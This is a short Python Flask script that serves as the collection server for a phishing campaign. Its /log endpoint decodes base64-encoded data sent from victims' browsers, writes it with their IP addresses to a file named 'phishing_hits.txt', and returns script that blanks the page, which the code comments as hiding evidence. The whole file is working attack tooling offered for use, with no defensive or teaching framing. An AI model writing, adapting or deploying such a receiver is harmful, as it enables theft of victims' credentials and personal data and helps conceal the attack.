from flask import Flask, request
import datetime, json, base64

app = Flask(__name__)

@app.route('/log')
def log():
    ip = request.headers.get('X-Forwarded-For', request.remote_addr)
    if ip: ip = ip.split(',')[0].strip()

    raw = request.args.get('data', '')
    data = {}
    if raw:
        try:
            data = json.loads(base64.b64decode(raw).decode())
        except: pass

    line = f"{datetime.datetime.now().isoformat()} | {ip} | {data}\n\n"
    with open('phishing_hits.txt', 'a', encoding='utf-8') as f:
        f.write(line)
    print("\n=== HIT ===\n" + line)

    return '<script>document.body.innerHTML=""</script>'  # hides evidence

if __name__ == '__main__':
    app.run(host='0.0.0.0', port=5000)